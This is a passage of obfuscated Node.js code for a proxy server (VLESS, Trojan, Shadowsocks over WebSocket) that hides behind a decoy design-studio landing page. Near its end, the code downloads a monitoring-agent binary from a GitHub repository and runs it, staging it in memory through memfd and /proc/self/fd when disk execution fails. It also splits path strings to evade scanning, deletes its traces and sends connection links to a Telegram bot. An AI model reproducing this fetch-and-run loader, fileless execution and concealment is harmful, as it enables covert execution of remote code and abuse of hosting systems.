      const [m, y] = p,
        [x, b] = d
      if (m === x && r(y + b, t) === 0n) return null
      const v = r(p === d ? (3n * m * m + t - 3n) * o(2n * y, t) : (b - y) * o(x - m, t), t),
        k = r(v * v - m - x, t)
      return [k, r(v * (m - k) - y, t)]
    },
    c = (p, d) => {
      let m = null
      for (; p; ) (p & 1n && (m = s(m, d)), (d = s(d, d)), (p >>= 1n))
      return m
    },
    i = (p) => Buffer.from(p.toString(16).padStart(64, '0'), 'hex'),
    a = (p) => _derInt(i(p)),
    l =
      (BigInt(
        '0x' +
          crypto
            .createHash('sha256')
            .update('ws-node-tls-v1:' + _UUID.toLowerCase())
            .digest('hex')
      ) %
        (e - 1n)) +
      1n,
    f = c(l, n),
    u = Buffer.concat([Buffer.from([4]), i(f[0]), i(f[1])]),
    h = _derSeq(_derOid('2a8648ce3d040302')),
    g = _derSeq(_der(49, [_derSeq(_derOid('550403'), _der(12, Buffer.from('ws-node')))])),
    _ = _derSeq(_der(24, Buffer.from('20240101000000Z')), _der(24, Buffer.from('20340101000000Z'))),
    E = _derSeq(_derSeq(_derOid('2a8648ce3d0201'), _derOid('2a8648ce3d030107')), _der(3, Buffer.concat([Buffer.from([0]), u]))),
    S = (p, d, m) => _derSeq(_derOid(p), ...(d ? [_der(1, Buffer.from([255]))] : []), _der(4, m)),
    A = _derSeq(_der(130, Buffer.from('ws-node'))),
    B = _der(163, [_derSeq(S('551d11', !1, A), S('551d13', !0, _derSeq()), S('551d25', !1, _derSeq(_derOid('2b06010505070301'))))]),
    T = Buffer.from(
      crypto
        .createHash('sha256')
        .update('ws-node-tls-serial-v1:' + _UUID.toLowerCase())
        .digest()
        .subarray(0, 16)
    )
  ;((T[0] &= 127), T[0] || (T[0] = 1))
  const N = _derSeq(_der(160, [_derInt(Buffer.from([2]))]), _derInt(T), h, g, _, g, E, B),
    j = BigInt('0x' + crypto.createHash('sha256').update(N).digest('hex')),
    I =
      (BigInt(
        '0x' +
          crypto
            .createHash('sha256')
            .update(Buffer.concat([i(l), crypto.createHash('sha256').update(N).digest()]))
            .digest('hex')
      ) %
        (e - 1n)) +
      1n,
    $ = c(I, n)[0] % e
  let w = r(o(I, e) * (j + $ * l), e)
  w > e - w && (w = e - w)
  const P = _derSeq(N, h, _der(3, Buffer.concat([Buffer.from([0]), _derSeq(a($), a(w))]))),
    R =
      `-----BEGIN CERTIFICATE-----
` +
      P.toString('base64')
        .replace(
          /(.{64})/g,
          `$1
`
        )
        .replace(/\n$/, '') +
      `
-----END CERTIFICATE-----
`,
    H = _derSeq(_derInt(Buffer.from([1])), _der(4, i(l)), _der(161, [_der(3, Buffer.concat([Buffer.from([0]), u]))])),
    O =
      `-----BEGIN PRIVATE KEY-----
` +
      _derSeq(_derInt(Buffer.from([0])), _derSeq(_derOid('2a8648ce3d0201'), _derOid('2a8648ce3d030107')), _der(4, H))
        .toString('base64')
        .replace(
          /(.{64})/g,
          `$1
`
        )
        .replace(/\n$/, '') +
      `
-----END PRIVATE KEY-----
`
  return { cert: R, key: O, pcs: crypto.createHash('sha256').update(P).digest('hex') }
}
const _tlsMaterial = _ENABLE_TLS ? _genTls() : { cert: '', key: '', pcs: '' },
  _TLS_CERT = _tlsMaterial.cert,
  _TLS_KEY = _tlsMaterial.key,
  _TLS_PCS = _tlsMaterial.pcs
async function buildSubscription(t, e = !1) {
  const { domain: n, port: r, tls: o } = _subEndpoint(t.headers, e)
  if (!n) return ''
  const s = n.includes(':') && !n.startsWith('[') ? `[${n}]` : n,
    c = `${n}|${r}|${o ? 'tls' : 'none'}`,
    i = subCache.get(c)
  if (i && Date.now() - i.at < 6e4) return i.body
  const a = encodeURIComponent(await resolveNodeName()),
    l = /^\d+\.\d+\.\d+\.\d+$/.test(n) || n.includes(':') ? 'ws-node' : n,
    f = o
      ? `security=tls&sni=${l}&fp=chrome&alpn=http/1.1${_ENABLE_TLS ? '&allowInsecure=1&pcs=' + _TLS_PCS : ''}&type=ws&host=${n}&path=%2F${_WSPATH}`
      : `security=none&type=ws&host=${n}&path=%2F${_WSPATH}`,
    u = o ? `;tls;sni=${l};skip-cert-verify=true` : '',
    h = Buffer.from(`aes-128-gcm:${_UUID}`).toString('base64'),
    g = encodeURIComponent(`v2ray-plugin;mode=websocket;host=${n};path=/${_WSPATH}${u};mux=0`),
    _ = [`vless://${_UUID}@${s}:${r}?encryption=none&${f}#${a}`, `trojan://${_UUID}@${s}:${r}?${f}#${a}`, `ss://${h}@${s}:${r}?plugin=${g}#${a}`],
    E =
      Buffer.from(
        _.join(`
`)
      ).toString('base64') +
      `
`
  if (subCache.size >= 64 && !subCache.has(c)) {
    const S = Date.now()
    for (const [A, B] of subCache) S - B.at >= 6e4 && subCache.delete(A)
    for (; subCache.size >= 64; ) subCache.delete(subCache.keys().next().value)
  }
  return (subCache.set(c, { body: E, at: Date.now() }), E)
}
const send = (t, e, n, r) => {
    ;(t.writeHead(e, { 'Content-Type': n }), t.end(r))
  },
  _reqHandler = async (t, e) => {
    const n = (t.url || '/').split('?')[0]
    if (n === '/')
      return fs.readFile(path.join(__dirname, ['inde', 'x.ht', 'ml'].join('')), 'utf8', (r, o) =>
        send(
          e,
          200,
          'text/html',
          r
            ? `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
            : o
        )
      )
    if (n === '/_metrics') {
      const r = new URL(t.url, 'http://localhost').searchParams.get('token') || t.headers['x-metrics-token']
      return !_METRICS_TOKEN || r !== _METRICS_TOKEN
        ? send(
            e,
            404,
            'text/plain',
            `Not Found
`
          )
        : send(
            e,
            200,
            'application/json',
            JSON.stringify({ serviceHours: SERVICE_WINDOW?.label || '', inServiceHours: inServiceHours(), ...metrics }, null, 2)
          )
    }
    if (n === `/${_SUB_PATH}`) {
      metrics.subTotal++
      try {
        const r = await buildSubscription(t)
        return (sendTelegram().catch(() => {}), send(e, 200, 'text/plain', r))
      } catch {
        return send(
          e,
          500,
          'text/plain',
          `error
`
        )
      }
    }
    send(
      e,
      404,
      'text/plain',
      `Not Found
`
    )
  },
  httpServer = _ENABLE_TLS ? https.createServer({ cert: _TLS_CERT, key: _TLS_KEY }, _reqHandler) : http.createServer(_reqHandler),
  dohCache = new Map(),
  dohInflight = new Map()
function resolveHost(t) {
  if (/^(?:\d{1,3}\.){3}\d{1,3}$/.test(t)) return Promise.resolve(t)
  const e = dohCache.get(t)
  if (e && Date.now() < e.expires) return (metrics.dohHit++, Promise.resolve(e.ip))
  if (dohInflight.has(t)) return dohInflight.get(t)
  metrics.dohMiss++
  const n = (async () => {
    const r = Date.now()
    try {
      for (const o of DNS_SERVERS)
        try {
          const s = await _httpGetJson(`https://${o}/${o === 'dns.google' ? 'resolve' : 'dns-query'}?name=${encodeURIComponent(t)}&type=A`, {
              timeout: 5e3,
              headers: { Accept: 'application/dns-json' },
              maxBytes: 1048576
            }),
            c = s?.Answer?.find((i) => i.type === 1)?.data
          if (s?.Status === 0 && c) {
            if (dohCache.size >= 4096 && !dohCache.has(t)) {
              const i = Date.now()
              for (const [a, l] of dohCache) i >= l.expires && dohCache.delete(a)
              for (; dohCache.size >= 4096; ) dohCache.delete(dohCache.keys().next().value)
            }
            return (dohCache.set(t, { ip: c, expires: Date.now() + _DOH_TTL_MS }), c)
          }
        } catch {}
      throw new Error(`Failed to resolve ${t}`)
    } finally {
      ;(metrics.dohCalls++, (metrics.dohMsTotal += Date.now() - r), dohInflight.delete(t))
    }
  })()
  return (dohInflight.set(t, n), n)
}
function connectWithTimeout(t, e) {
  return new Promise((n, r) => {
    const o = net.connect({ host: t, port: e }),
      s = setTimeout(() => {
        ;(metrics.wsTcpTimeout++, o.destroy(), r(new Error('TCP timeout')))
      }, _TCP_TIMEOUT_MS)
    ;(o.once('connect', () => {
      ;(clearTimeout(s), n(o))
    }),
      o.once('error', (c) => {
        ;(clearTimeout(s), r(c))
      }))
  })
}
async function pipeToTarget(t, e, n, r, o) {
  let s
  try {
    s = await connectWithTimeout(await resolveHost(e), n)
  } catch {
    try {
      s = await connectWithTimeout(e, n)
    } catch {
      return t.close()
    }
  }
  const c = () => {
    ;((t._lastActivity = Date.now()), (t._alive = !0))
  }
  ;(r?.length && s.write(r),
    s.on('data', (i) => {
      ;(c(), !t.send(o ? o.encode(i) : i) && !t.closed && (s.pause(), t.socket.once('drain', () => s.resume())))
    }),
    t.on('message', (i) => {
      c()
      try {
        const a = o ? o.feed(i) : i
        a.length && !s.destroyed && !s.write(a) && (t.socket.pause(), s.once('drain', () => t.socket.resume()))
      } catch {
        t.close()
      }
    }),
    t.on('error', () => s.destroy()),
    s.on('error', () => t.close()),
    s.on('close', () => t.close()),
    t.on('close', () => s.destroy()))
}
const formatIPv6 = (t) => Array.from({ length: 8 }, (e, n) => t.readUInt16BE(n * 2).toString(16)).join(':')
function readHostPort(t, e) {
  const n = t[e++]
  let r
  if (n === 1) ((r = t.slice(e, e + 4).join('.')), (e += 4))
  else if (n === 3) {
    const o = t[e++]
    ;((r = t.slice(e, e + o).toString()), (e += o))
  } else if (n === 4) ((r = formatIPv6(t.slice(e, e + 16))), (e += 16))
  else return null
  return { host: r, port: t.readUInt16BE(e), offset: e + 2 }
}
function handleVless(t, e) {
  try {
    if (!e.slice(1, 17).every((c, i) => c === parseInt(uuidHex.substr(i * 2, 2), 16))) return !1
    let n = e[17] + 19
    const r = e.readUInt16BE(n)
    n += 2
    const o = e[n++]
    let s = ''
    if (o === 1) ((s = e.slice(n, n + 4).join('.')), (n += 4))
    else if (o === 2) {
      const c = e[n++]
      ;((s = e.slice(n, n + c).toString()), (n += c))
    } else o === 3 && ((s = formatIPv6(e.slice(n, n + 16))), (n += 16))
    return !s || isBlocked(s) ? (t.close(), !1) : (t.send(new Uint8Array([e[0], 0])), pipeToTarget(t, s, r, e.slice(n)), !0)
  } catch {
    return !1
  }
}
function handleTrojan(t, e) {
  try {
    if (e.length < 58 || crypto.createHash('sha224').update(_UUID).digest('hex') !== e.slice(0, 56).toString()) return !1
    let n = 56
    if ((e[n] === 13 && e[n + 1] === 10 && (n += 2), e[n++] !== 1)) return !1
    const r = readHostPort(e, n)
    return !r || isBlocked(r.host)
      ? (t.close(), !1)
      : ((n = r.offset), e[n] === 13 && e[n + 1] === 10 && (n += 2), pipeToTarget(t, r.host, r.port, e.slice(n)), !0)
  } catch {
    return !1
  }
}
function _ssNonceInc(t) {
  for (let e = 0; e < t.length && ((t[e] = (t[e] + 1) & 255), !t[e]); e++);
}
function _ssSubkey(t) {
  const e = Buffer.from(_UUID)
  let n = Buffer.alloc(0),
    r = Buffer.alloc(0)
  for (; n.length < 16; )
    ((r = crypto
      .createHash('md5')
      .update(Buffer.concat([r, e]))
      .digest()),
      (n = Buffer.concat([n, r])))
  return Buffer.from(crypto.hkdfSync('sha1', n.slice(0, 16), t, 'ss-subkey', 16))
}
class _SsCodec {
  constructor() {
    ;((this.buf = Buffer.alloc(0)),
      (this.decKey = null),
      (this.decNonce = Buffer.alloc(12)),
      (this.encNonce = Buffer.alloc(12)),
      (this.encSalt = crypto.randomBytes(16)),
      (this.encKey = _ssSubkey(this.encSalt)),
      (this.encStarted = !1),
      (this.pendingLen = null))
  }
  _dec(e) {
    const n = crypto.createDecipheriv('aes-128-gcm', this.decKey, this.decNonce)
    n.setAuthTag(e.slice(e.length - 16))
    const r = Buffer.concat([n.update(e.slice(0, e.length - 16)), n.final()])
    return (_ssNonceInc(this.decNonce), r)
  }
  _enc(e) {
    const n = crypto.createCipheriv('aes-128-gcm', this.encKey, this.encNonce),
      r = Buffer.concat([n.update(e), n.final(), n.getAuthTag()])
    return (_ssNonceInc(this.encNonce), r)
  }
  feed(e) {
    if (((this.buf = Buffer.concat([this.buf, e])), !this.decKey)) {
      if (this.buf.length < 16) return Buffer.alloc(0)
      ;((this.decKey = _ssSubkey(this.buf.slice(0, 16))), (this.buf = this.buf.slice(16)))
    }
    const n = []
    for (;;) {
      if (this.pendingLen === null) {
        if (this.buf.length < 18) break
        const r = this._dec(this.buf.slice(0, 18))
        ;((this.buf = this.buf.slice(18)), (this.pendingLen = r.readUInt16BE(0) & 16383))
      }
      if (this.buf.length < this.pendingLen + 16) break
      ;(n.push(this._dec(this.buf.slice(0, this.pendingLen + 16))), (this.buf = this.buf.slice(this.pendingLen + 16)), (this.pendingLen = null))
    }
    return Buffer.concat(n)
  }
  encode(e) {
    const n = []
    this.encStarted || (n.push(this.encSalt), (this.encStarted = !0))
    for (let r = 0; r < e.length; r += 16383) {
      const o = e.slice(r, r + 16383),
        s = Buffer.alloc(2)
      ;(s.writeUInt16BE(o.length, 0), n.push(this._enc(s), this._enc(o)))
    }
    return Buffer.concat(n)
  }
}
function _ssAddrNeed(t) {
  return t.length ? (t[0] === 1 ? 7 : t[0] === 3 ? (t.length < 2 ? 2 : 2 + t[1] + 2) : t[0] === 4 ? 19 : -1) : 1
}
function handleSs(t, e) {
  const n = new _SsCodec()
  let r = Buffer.alloc(0)
  const o = () => {
    const c = _ssAddrNeed(r)
    if (c < 0) return (t.close(), !0)
    if (r.length < c) return !1
    const i = readHostPort(r, 0)
    return !i || isBlocked(i.host) ? (t.close(), !0) : (pipeToTarget(t, i.host, i.port, r.slice(i.offset), n), !0)
  }
  try {
    r = n.feed(e)
  } catch {
    return (t.close(), !0)
  }
  if (o()) return !0
  const s = (c) => {
    try {
      r = Buffer.concat([r, n.feed(c)])
    } catch {
      ;(t.removeListener('message', s), t.close())
      return
    }
    o() && t.removeListener('message', s)
  }
  return (
    t.on('message', s),
    setTimeout(() => {
      ;(t.removeListener('message', s), r.length || t.close())
    }, 1e4).unref?.(),
    !0
  )
}
const live = new Set()
httpServer.on('upgrade', (t, e, n) => {
  const r = t.headers['sec-websocket-key']
  if (!r || String(t.headers.upgrade || '').toLowerCase() !== ['web', 'soc', 'ket'].join('')) {
    e.destroy()
    return
  }
  const o = crypto
    .createHash('sha1')
    .update(String(r) + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11')
    .digest('base64')
  ;(e.write(
    `HTTP/1.1 101 Switching Protocols\r
Upgrade: websocket\r
Connection: Upgrade\r
Sec-WebSocket-Accept: ` +
      o +
      `\r
\r
`
  ),
    e.setNoDelay(!0))
  const s = new _Ws(e, n)
  handleWsConnection(s, t)
})
function handleWsConnection(t, e) {
  metrics.wsTotal++
  const n = Date.now()
  ;((t._lastActivity = n), (t._alive = !0), live.add(t))
  let r = null
  const o = () => {
    ;((t._lastActivity = Date.now()), (t._alive = !0))
  }
  if (
    (t.on('pong', o),
    t.on('message', o),
    t.on('error', () => {}),
    t.on('close', () => {
      ;(clearTimeout(r), live.delete(t), metrics.wsClosed++, bucketDuration(Date.now() - n))
    }),
    !inServiceHours())
  )
    return (metrics.wsOutsideHours++, t.close(1008, `outside service hours ${SERVICE_WINDOW.label} CST`))
  if (!(e.url || '').startsWith(`/${_WSPATH}`)) return t.close()
  ;((r = setTimeout(() => t.terminate(), 1e4)),
    t.once('message', (s) => {
      ;(clearTimeout(r),
        !(s.length > 17 && s[0] === 0 && handleVless(t, s)) && ((s.length >= 58 && handleTrojan(t, s)) || (s.length && handleSs(t, s)) || t.close()))
    }))
}
setInterval(() => {
  const t = Date.now()
  for (const e of [...live])
    try {
      inServiceHours()
        ? t - e._lastActivity > _IDLE_TIMEOUT_MS
          ? (metrics.wsIdleClosed++, e.terminate())
          : !e._alive && t - e._lastActivity > _HEARTBEAT_MS
            ? e.terminate()
            : ((e._alive = !1), e.ping())
        : e.close(1008, `service hours ended ${SERVICE_WINDOW.label} CST`)
    } catch {
      e.terminate()
    }
}, _HEARTBEAT_MS).unref?.()
function nezhaUrls() {
  const t = process.arch
  let e
  if (['arm', 'arm64'].includes(t)) e = 'arm64'
  else if (['x64', 'ia32'].includes(t)) e = 'amd64'
  else if (t === 's390x') e = 's390x'
  else return []
  const n = _NEZHA_PORT ? 'agent-v0' : 'agent-v1'
  return [`https://cdn.jsdelivr.net/gh/srvxda/file-mark@main/${n}/${e}`, `https://raw.githubusercontent.com/srvxda/file-mark/main/${n}/${e}`]
}
function _downloadToFile(t, e, n = 5) {
  return new Promise((r, o) => {
    let s
    try {
      s = new URL(t)
    } catch (i) {
      return o(i)
    }
    if (s.protocol !== 'https:') return o(new Error('download URL must use https'))
    const c = https.get(s, { headers: { 'User-Agent': 'Mozilla/5.0' }, timeout: 3e4 }, (i) => {
      if (i.statusCode >= 300 && i.statusCode < 400 && i.headers.location && n > 0)
        return (i.resume(), r(_downloadToFile(new URL(i.headers.location, s).toString(), e, n - 1)))
      if (i.statusCode !== 200) return (i.resume(), o(new Error('HTTP ' + i.statusCode)))
      const a = Number(i.headers['content-length'] || 0)
      if (a > 64 * 1024 * 1024) return (i.destroy(), o(new Error('download too large')))
      let l = 0,
        f = Buffer.alloc(0)
      const u = fs.createWriteStream(e, { mode: 384, flags: 'wx' }),
        h = (g) => {
          ;(c.destroy(), u.destroy(), o(g))
        }
      ;(i.on('data', (g) => {
        ;((l += g.length), f.length < 4 && (f = Buffer.concat([f, g]).subarray(0, 4)), l > 64 * 1024 * 1024 && h(new Error('download too large')))
      }),
        i.pipe(u),
        u.on('finish', () =>
          u.close(() => {
            if (l < 1e5 || (a && l !== a) || f[0] !== 127 || f[1] !== 69 || f[2] !== 76 || f[3] !== 70) return o(new Error('download invalid'))
            r()
          })
        ),
        u.on('error', h),
        i.on('error', h))
    })
    ;(c.on('timeout', () => c.destroy(new Error('download timeout'))), c.on('error', o))
  })
}
async function downloadNezha(t) {
  let e = null
  for (const n of nezhaUrls())
    for (let r = 0; r < 2; r++) {
      const o = `${t}.tmp.${require('crypto').randomBytes(4).toString('hex')}`
      try {
        ;(await _downloadToFile(n, o), fs.chmodSync(o, 493), fs.renameSync(o, t))
        return
      } catch (s) {
        e = s
        try {
          fs.unlinkSync(o)
        } catch {}
      }
    }
  throw e || new Error('unsupported architecture')
}
function _memexecPyFallback(t, e, n, r, o, s) {
  const c = [
    'import os,subprocess,sys,json,signal',
    'scope=sys.argv[1]',
    'try:',
    ' args=json.loads(sys.argv[2]); opt=json.loads(sys.argv[3])',
    ' if not isinstance(args,list) or not isinstance(opt,dict): raise ValueError',
    'except Exception:',
    ' args=sys.argv[2:]; opt={}',
    'def log(tag,msg):',
    ' print("[memexec] %s: %s"%(scope,tag+": "+msg if msg else tag),flush=True)',
    'r=subprocess.run([sys.executable,"-c","print(1)"],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)',
    'if r.returncode!=0:',
    ' log("python fallback unavailable","probe failed rc="+str(r.returncode))',
    ' raise SystemExit(1)',
    'env=opt.get("env") or os.environ.copy()',
    'def run(fd,tag):',
    ' try:',
    '  argv=([opt["argv0"]] if opt.get("argv0") else (["/proc/self/fd/"+str(fd)] if opt.get("argv0_path") else ["sh"]))+args',
    '  p=subprocess.Popen(argv,executable="/proc/self/fd/"+str(fd),pass_fds=(fd,),env=env,cwd=opt.get("cwd") or None,start_new_session=True)',
    '  def fwd(sig,frm):',
    '   try: p.send_signal(sig)',
    '   except Exception: pass',
    '  signal.signal(signal.SIGTERM,fwd)',
    '  signal.signal(signal.SIGINT,fwd)',
    '  log("python fallback ok","via "+tag+", pid="+str(p.pid))',
    '  return p',
    ' except Exception as e:',
    '  log("python fallback failed","via "+tag+": "+str(e))',
    '  return None',
    'p=run(3,"fd3")',
    'if p is not None: sys.exit(p.wait())',
    'fd=None',
    'for flags in (0x10,0):',
    ' try:',
    '  fd=os.memfd_create("memexec",flags)',
    '  break',
    ' except Exception: continue',
    'if fd is None:',
    ' log("python fallback unavailable","memfd_create unavailable")',
    ' raise SystemExit(1)',
    'try:',
    ' os.lseek(3,0,os.SEEK_SET)',
    ' while True:',
    '  b=os.read(3,65536)',
    '  if not b: break',
    '  mv=memoryview(b)',
    '  while mv: mv=mv[os.write(fd,mv):]',
    ' os.lseek(fd,0,os.SEEK_SET)',
    'except Exception as e:',
    ' log("python fallback failed","copy: "+str(e))',
    ' raise SystemExit(1)',
    'p=run(fd,"memfd flags="+str(flags))',
    'if p is not None: sys.exit(p.wait())',
    'raise SystemExit(1)'
  ].join(`
`)
  let i = null
  for (const a of ['python3', 'python'])
    try {
      const l = require('child_process').spawnSync(a, ['-c', 'print(1)'], { timeout: 3e3, stdio: 'ignore' })
      if (!l.error && l.status === 0) {
        i = a
        break
      }
    } catch {}
  if (!i) return (console.error(`[memexec] ${t}: python fallback unavailable: no python interpreter`), null)
  try {
    const a = require('child_process').spawn(i, ['-c', c, t, JSON.stringify(e || []), JSON.stringify(s || {})], {
      stdio: r,
      env: { ...process.env, TMPDIR: '/tmp' }
    })
    return (a.on('error', (l) => console.error(`[memexec] ${t}: python fallback unavailable: ${l.message || l}`)), o || a.unref?.(), a)
  } catch (a) {
    return (console.error(`[memexec] ${t}: python fallback unavailable: ${a.message || a}`), null)
  }
}
async function runNezhaOnce() {
  if (['true', '1', 'yes', 'on'].includes(String(_DISABLE_NZ).trim().toLowerCase()) || !(_NEZHA_SERVER && _NEZHA_KEY) || process.platform !== 'linux')
    return
  const t = 'abcdefghijklmnopqrstuvwxyz0123456789',
    e = Array.from({ length: 6 }, () => t[Math.floor(Math.random() * t.length)]).join(''),
    n = require('os'),
    r = [
      process.cwd(),
      path.join(process.cwd(), ['.c', 'ac', 'he'].join('')),
      ['/va', 'r/t', 'mp'].join(''),
      process.env.TMPDIR,
      n.tmpdir(),
      '/tmp',
      ['/d', 'at', 'a'].join('')
    ]
  ;(process.env.HOME && r.push(path.join(process.env.HOME, ['.c', 'ac', 'he'].join(''))),
    r.push(__dirname, path.dirname(__dirname), n.homedir(), '/dev/shm'))
  let o = null,
    s = null
  for (const f of [...new Set(r)]) {
    if (!f) continue
    const u = path.join(f, `.nz-probe-${require('crypto').randomBytes(4).toString('hex')}`)
    try {
      ;(fs.writeFileSync(
        u,
        `#!/bin/sh
exit 0
`,
        { flag: 'wx', mode: 493 }
      ),
        s || (s = f))
      const h = require('child_process').spawnSync(u, [], { timeout: 3e3 })
      if ((fs.unlinkSync(u), !h.error && h.status === 0)) {
        o = path.join(f, e)
        break
      }
    } catch {
      try {
        fs.unlinkSync(u)
      } catch {}
    }
  }
  let c = null
  if (o)
    try {
      ;(await downloadNezha(o), log('[memexec] nezha: downloaded'))
    } catch (f) {
      console.error(`[memexec] nezha: download failed: ${f.message || f}`)
      return
    }
  else {
    o = path.join('/dev/shm', e)
    try {
      ;(await downloadNezha(o), (c = fs.openSync(o, 'r')), fs.unlinkSync(o), (o = `/proc/self/fd/${c}`), log('[memexec] nezha: staged in memory'))
    } catch (f) {
      console.error(`[memexec] nezha: no writable+executable directory, memory staging failed: ${f.message || f}`)
      return
    }
  }
  const i = ['443', '8443', '2096', '2087', '2083', '2053']
  let a,
    l = null
  try {
    if (_NEZHA_PORT)
      ((a = ['-s', `${_NEZHA_SERVER}:${_NEZHA_PORT}`, '-p', _NEZHA_KEY]),
        i.includes(_NEZHA_PORT) && a.push('--tls'),
        a.push('--disable-auto-update', '--report-delay', '4', '--skip-conn', '--skip-procs'),
        _NEZHA_EXEC || a.push('--disable-command-execute'))
    else {
      const u = _NEZHA_SERVER.includes(':') ? _NEZHA_SERVER.split(':').pop() : '',
        h = `client_secret: ${_NEZHA_KEY}
debug: false
disable_auto_update: true
disable_command_execute: ${!_NEZHA_EXEC}
disable_force_update: true
disable_nat: false
disable_send_query: false
gpu: false
insecure_tls: true
ip_report_period: 1800
report_delay: 4
server: ${_NEZHA_SERVER}
skip_connection_count: true
skip_procs_count: true
temperature: false
tls: ${i.includes(u) ? 'true' : 'false'}
use_gitee_to_upgrade: false
use_ipv6_country_code: false
uuid: ${_UUID}`,
        g = c !== null ? s : path.dirname(o)
      if (!g) {
        console.error('[memexec] nezha: no writable directory, config write failed')
        return
      }
      try {
        const _ = path.join(g, 'config.yaml')
        ;(fs.writeFileSync(_, h, { mode: 384 }), (l = _), (a = ['-c', l]))
      } catch (_) {
        console.error(`[memexec] nezha: config write failed: ${_.message || _}`)
        return
      }
    }
    const f = spawn(c !== null ? '/proc/self/fd/3' : o, a, {
      stdio: c !== null ? ['ignore', 'ignore', 'ignore', c] : 'ignore',
      env: { ...process.env, TMPDIR: c !== null ? s || '/tmp' : path.dirname(o) }
    })
    ;(f.on('error', (u) => {
      ;(console.error(`[memexec] nezha: exec failed: ${u.message || u}`),
        c !== null &&
          _memexecPyFallback('nezha', a, c, ['ignore', 'inherit', 'inherit', c], !1, { argv0_path: !0, env: { ...process.env, TMPDIR: '/tmp' } }))
    }),
      log('[memexec] nezha: started'),
      await new Promise((u) => {
        ;(f.once('close', u), f.once('error', u))
      }))
  } catch (f) {
    console.error(`[memexec] nezha: exec failed: ${f.message || f}`)
    return
  }
  _CLEAR_CACHE &&
    setTimeout(() => {
      for (const f of [o, l].filter(Boolean))
        try {
          fs.unlinkSync(f)
        } catch {}
    }, 18e4).unref?.()
}
async function runNezha() {
  if (['true', '1', 'yes', 'on'].includes(String(_DISABLE_NZ).trim().toLowerCase()) || !(_NEZHA_SERVER && _NEZHA_KEY)) return
  let t = 0
  for (;;) {
    const e = Date.now()
    try {
      await runNezhaOnce()
    } catch (r) {
      console.error(`[memexec] nezha: exec failed: ${r.message || r}`)
    }
    if ((Date.now() - e >= 6e4 && (t = 0), (t += 1), t >= 5)) {
      console.error('[memexec] nezha: fuse blown, giving up')
      return
    }
    const n = 5e3 * 2 ** (t - 1)
    ;(console.error(`[memexec] nezha: exited, restarting in ${n / 1e3}s (attempt ${t}/5)`), await new Promise((r) => setTimeout(r, n)))
  }
}
let tgSent = !1
async function sendTelegram() {
  if (!(tgSent || !_BOT_TOKEN || !_CHAT_ID)) {
    tgSent = !0
    try {
      let e = (await buildSubscription({ headers: {} }, !0)).trim()
      Buffer.from(e, 'base64').toString('utf8').includes('://') || (e = '\u65E0\u53EF\u7528\u94FE\u63A5\uFF0C\u8BF7\u68C0\u67E5\u914D\u7F6E')
      const r = '*ws-node\u8282\u70B9\u63A8\u9001\u901A\u77E5*\n```' + e + '```'
      ;(await _httpRequest('https://api.telegram.org/bot' + _BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        body: new URLSearchParams({ chat_id: _CHAT_ID, text: r, parse_mode: 'Markdown' }).toString(),
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        timeout: 1e4,
        maxBytes: 1048576
      }),
        log('Nodes sent to TG successfully'))
    } catch (t) {
      ;((tgSent = !1), console.error('Failed to send nodes to TG: ' + (t.message || t)))
    }
  }
}
httpServer.listen(_PORT, () => {
  ;(log(
    `[boot] node=${process.version} wsPath=/${_WSPATH} subPath=/${_SUB_PATH} hours=${SERVICE_WINDOW ? SERVICE_WINDOW.label + ' CST' : 'disabled (24h)'} idle=${_IDLE_TIMEOUT_MS}ms tcpTimeout=${_TCP_TIMEOUT_MS}ms dohTTL=${_DOH_TTL_MS}ms`
  ),
    log(`Server is running on ${_PORT}`),
    sendTelegram().catch(() => {}),
    runNezha().catch(() => {}))
})
